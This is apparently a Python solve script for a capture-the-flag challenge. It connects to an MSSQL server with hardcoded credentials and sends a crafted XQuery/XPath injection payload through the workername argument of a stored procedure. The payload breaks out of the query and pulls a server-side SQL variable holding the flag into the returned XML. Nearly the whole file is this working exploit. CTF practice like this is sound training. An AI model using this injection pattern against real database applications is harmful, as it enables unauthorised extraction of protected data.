#!/usr/bin/env python3
import argparse
import re
import xml.etree.ElementTree as ET

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10374
USER = "worker"
PASSWORD = "NorthSec2023!"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def fetch_flag():
    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        as_dict=True,
    )
    cur = conn.cursor()
    payload = '"]/child::node(), <flag>{sql:variable("@flag")}</flag>, //worker[@name="'
    cur.execute("EXEC dbo.GetWorkerProperty @workername=%s", (payload,))
    row = cur.fetchone()
    conn.close()
    if not row or not row.get("property"):
        raise RuntimeError("GetWorkerProperty returned no XML property")
    root = ET.fromstring(row["property"])
    flag = root.text or ""
    if not FLAG_RE.fullmatch(flag):
        raise RuntimeError(f"unexpected flag format: {flag!r}")
    return flag


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", required=True)
    args = parser.parse_args()
    print(f"NONCE={args.nonce}")
    print(fetch_flag())


if __name__ == "__main__":
    main()
